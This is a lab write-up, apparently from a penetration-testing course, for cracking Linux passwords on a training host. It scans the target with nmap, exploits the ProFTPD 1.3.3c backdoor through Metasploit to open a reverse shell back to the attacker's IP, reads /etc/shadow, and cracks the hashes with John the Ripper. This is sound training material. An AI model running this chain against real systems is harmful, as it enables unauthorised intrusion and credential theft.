# Password Cracker: Linux

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a vulnerable application will be accessible at **demo.ine.local**.

**Objective:** Run the following auxiliary module against the target:

* auxiliary/analyze/crack\_linux

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (458).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/unix/ftp/proftpd_133c_backdoor
set payload payload/cmd/unix/reverse
set rhosts demo.ine.local
set lhost 192.25.125.2
run
```

<figure><img src="../../../../../.gitbook/assets/image (459).png" alt=""><figcaption></figcaption></figure>

```sh
cat /etc/shadow
```

<figure><img src="../../../../../.gitbook/assets/image (460).png" alt=""><figcaption></figcaption></figure>

```sh
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

<figure><img src="../../../../../.gitbook/assets/image (461).png" alt=""><figcaption></figcaption></figure>
